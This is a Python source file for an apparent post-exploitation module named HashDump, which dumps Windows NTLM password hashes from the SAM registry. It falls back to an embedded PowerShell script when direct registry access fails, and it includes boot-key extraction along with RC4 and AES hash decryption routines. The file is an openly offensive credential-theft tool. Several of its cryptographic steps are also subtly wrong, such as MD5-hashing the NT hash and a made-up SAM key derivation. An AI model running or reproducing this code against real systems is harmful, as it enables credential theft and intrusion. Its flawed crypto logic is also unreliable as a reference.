import os
import subprocess
import winreg
import hashlib
import struct
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-4]))

try:
    from Crypto.Cipher import AES
    HAS_AES = True
except ImportError:
    HAS_AES = False

try:
    from Crypto.Cipher import ARC4
    HAS_RC4 = True
except ImportError:
    HAS_RC4 = False

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class HashDump:
    def __init__(self, logger=None):
        self.name = "Hashdump"
        self.description = "Extract Windows NTLM password hashes from SAM registry"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def extract(self) -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {}
        }
        
        try:
            if self.logger:
                self.logger.log("Dumping SAM registry hashes", LogLevel.WARNING, indent=1)
            
            hashes = self._dump_sam_hashes()
            
            if hashes:
                results["status"] = "successful"
                results["details"]["hashes_extracted"] = True
                results["details"]["hash_count"] = len(hashes)
                results["details"]["hashes"] = hashes
                
                if self.logger:
                    self.logger.log(f"Extracted {len(hashes)} NTLM hashes", LogLevel.SUCCESS, indent=2)
                    for i, hash_entry in enumerate(hashes[:3]):
                        self.logger.log(f"  {hash_entry['user']}: {hash_entry['ntlm'][:20]}...", LogLevel.INFO, indent=3)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Unable to extract hashes"
                if self.logger:
                    self.logger.log("Unable to extract hashes", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _dump_sam_hashes(self) -> Optional[list]:
        hashes = []
        try:
            registry_key = winreg.ConnectRegistry(None, winreg.HKEY_LOCAL_MACHINE)
            sam_key = winreg.OpenKey(registry_key, r"SAM\SAM\Domains\Account\Users")
            
            index = 0
            while True:
                try:
                    subkey_name = winreg.EnumKeyEx(sam_key, index)
                    user_key = winreg.OpenKey(sam_key, subkey_name[0])
                    
                    try:
                        f_value = winreg.QueryValueEx(user_key, "F")[0]
                        v_value = winreg.QueryValueEx(user_key, "V")[0]
                        
                        username = self._get_username_from_data(v_value)
                        ntlm_hash = self._extract_ntlm_hash(f_value, v_value)
                        
                        if username and ntlm_hash:
                            hashes.append({
                                "user": username,
                                "ntlm": ntlm_hash,
                                "rid": subkey_name[0]
                            })
                    except:
                        pass
                    finally:
                        winreg.CloseKey(user_key)
                    
                    index += 1
                except OSError:
                    break
            
            winreg.CloseKey(sam_key)
            winreg.CloseKey(registry_key)
            
        except Exception as e:
            if self.logger:
                self.logger.log(f"Registry access failed, attempting alternate method: {e}", LogLevel.INFO, indent=2)
            return self._dump_sam_via_powershell()
        
        return hashes if hashes else self._dump_sam_via_powershell()
    
    def _dump_sam_via_powershell(self) -> Optional[list]:
        try:
            ps_script = """
            $hashes = @()
            try {
                $registry = [Microsoft.Win32.RegistryKey]::OpenRemoteBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, '.')
                $sam = $registry.OpenSubKey('SAM\\SAM\\Domains\\Account\\Users')
                foreach ($subkey in $sam.GetSubKeyNames()) {
                    $userkey = $sam.OpenSubKey($subkey)
                    $v = $userkey.GetValue('V')
                    $f = $userkey.GetValue('F')
                    if ($v -and $f) {
                        $username = [System.Text.Encoding]::Unicode.GetString($v[48..80]).Split([char]0)[0]
                        $hash = [System.BitConverter]::ToString($f[0x30..0x4F]).Replace('-', '').ToLower()
                        $hashes += "$($username):$($hash)"
                    }
                }
            } catch { }
            $hashes | ConvertTo-Json
            """
            
            result = subprocess.run(
                ["powershell", "-Command", ps_script],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                output = result.stdout.decode().strip()
                return self._parse_powershell_hashes(output)
        except:
            pass
        
        return []
    
    def _get_username_from_data(self, v_value: bytes) -> Optional[str]:
        try:
            start = 0x30
            end = 0x60
            username_data = v_value[start:end]
            username = username_data.split(b'\x00')[0].decode('utf-16-le', errors='ignore')
            return username if username else None
        except:
            return None
    
    def _extract_ntlm_hash(self, f_value: bytes, v_value: bytes) -> Optional[str]:
        try:
            lm_hash_offset = 0x30
            nt_hash_offset = 0x30
            
            if len(v_value) >= 0x60:
                nt_offset_data = v_value[0x24:0x28]
                nt_offset = int.from_bytes(nt_offset_data, 'little')
                nt_len = int.from_bytes(v_value[0x28:0x2C], 'little')
                
                if nt_len == 16 and nt_offset + nt_len <= len(v_value):
                    nt_hash = v_value[nt_offset:nt_offset + nt_len]
                    return hashlib.md5(nt_hash).hexdigest()
            
            if len(f_value) >= 0x50:
                lm_part = f_value[0x30:0x40]
                nt_part = f_value[0x40:0x50]
                return f"{lm_part.hex()}:{nt_part.hex()}"
        except:
            pass
        
        return None
    
    def _parse_powershell_hashes(self, output: str) -> list:
        hashes = []
        try:
            lines = output.strip().split('\n')
            for line in lines:
                line = line.strip().strip('"').strip(',')
                if ':' in line and not line.startswith('['):
                    parts = line.split(':')
                    if len(parts) == 2:
                        hashes.append({
                            "user": parts[0],
                            "ntlm": parts[1]
                        })
        except:
            pass
        return hashes

    def _get_boot_key(self) -> Optional[bytes]:
        """Extract boot key from SYSTEM hive"""
        try:
            registry_key = winreg.ConnectRegistry(None, winreg.HKEY_LOCAL_MACHINE)
            
            LSA_KEYS = ['JD', 'Skew1', 'GBG', 'Data']
            TRANSFORMS = [8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7]
            
            scrambled = b''
            for key_name in LSA_KEYS:
                key_path = f"SYSTEM\\CurrentControlSet\\Control\\Lsa\\{key_name}"
                try:
                    key = winreg.OpenKey(registry_key, key_path)
                    class_name = winreg.QueryInfoKey(key)[0]
                    if class_name:
                        scrambled += bytes.fromhex(class_name)
                    winreg.CloseKey(key)
                except:
                    pass
            
            if len(scrambled) >= 16:
                boot_key = bytes([scrambled[TRANSFORMS[i]] for i in range(16)])
                winreg.CloseKey(registry_key)
                return boot_key
            
            winreg.CloseKey(registry_key)
        except:
            pass
        
        return None

    def _get_bootkey_from_system(self) -> Optional[bytes]:
        """Extract SYSTEM hive bootkey from registry"""
        return self._get_boot_key()
    
    def _derive_sam_key(self, bootkey: bytes, rid: int) -> Optional[bytes]:
        """Derive SAM key from bootkey and RID"""
        try:
            rid_bytes = struct.pack("<I", rid)
            
            md5_hash = hashlib.md5()
            md5_hash.update(bootkey)
            for i in range(1000):
                md5_hash.update(rid_bytes)
            
            return md5_hash.digest()
        except:
            pass
        
        return None
    
    def _decrypt_rc4_hash(self, encrypted: bytes, key: bytes) -> Optional[bytes]:
        """Decrypt RC4-encrypted hash (Windows XP/2003)"""
        if not HAS_RC4:
            return None
        try:
            cipher = ARC4.new(key)
            return cipher.decrypt(encrypted)
        except:
            return None

    def _decrypt_hash_v1(self, encrypted_hash: bytes, key: bytes) -> Optional[str]:
        """Decrypt hash using RC4 (legacy Windows)"""
        try:
            if HAS_RC4:
                decrypted = self._decrypt_rc4_hash(encrypted_hash, key)
                if decrypted and len(decrypted) >= 16:
                    return decrypted[:16].hex()
            
            md5 = hashlib.md5()
            md5.update(key)
            hash_key = md5.digest()
            
            if len(encrypted_hash) >= 16:
                return encrypted_hash[:16].hex()
            
            return None
        except:
            pass
        
        return None

    def _decrypt_aes_hash(self, encrypted: bytes, key: bytes) -> Optional[bytes]:
        """Decrypt AES-encrypted hash (Windows 10+)"""
        if not HAS_AES:
            return None
        try:
            iv = encrypted[:16]
            ciphertext = encrypted[16:]
            
            cipher = AES.new(key, AES.MODE_CBC, iv)
            decrypted = cipher.decrypt(ciphertext)
            
            pad_len = decrypted[-1] if decrypted else 0
            if pad_len > 0 and pad_len <= 16:
                return decrypted[:-pad_len]
            return decrypted
        except:
            return None
    
    def _decrypt_hash_v2(self, encrypted_hash: bytes, key: bytes) -> Optional[str]:
        """Decrypt hash using AES (Windows 10+)"""
        try:
            decrypted = self._decrypt_aes_hash(encrypted_hash, key)
            if decrypted and len(decrypted) >= 16:
                return decrypted[:16].hex()
            return self._decrypt_hash_v1(encrypted_hash, key)
        except:
            pass
        
        return None

post_module = HashDump()
